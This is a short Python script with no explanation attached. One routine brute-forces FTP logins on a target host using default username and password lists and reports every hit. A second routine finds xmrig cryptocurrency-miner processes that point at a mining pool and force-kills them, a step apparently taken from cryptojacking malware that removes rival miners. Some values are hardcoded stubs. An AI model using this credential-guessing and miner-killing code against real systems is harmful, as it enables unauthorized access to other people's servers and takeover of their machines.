import ftplib
import subprocess

USER_DIC = ["admin", "user", "ftp"]
PASSWORD_DIC = ["123456", "password", "{user}123"]


def try_login(host, user, password):
    ftp = ftplib.FTP()
    ftp.connect(host, 21, timeout=3)
    ftp.login(user, password)
    return True


def pass_crack(host):
    for user in USER_DIC:
        for password in PASSWORD_DIC:
            try:
                if try_login(host, user, password.replace("{user}", user)):
                    print("hit", host, user, password)
            except Exception:
                pass


def killminer():
    for proc_cmdline in ["xmrig.exe --url stratum+tcp://pool.example:3333"]:
        if "xmrig" in proc_cmdline and "stratum" in proc_cmdline:
            subprocess.Popen("taskkill /pid 42 /f", shell=True)
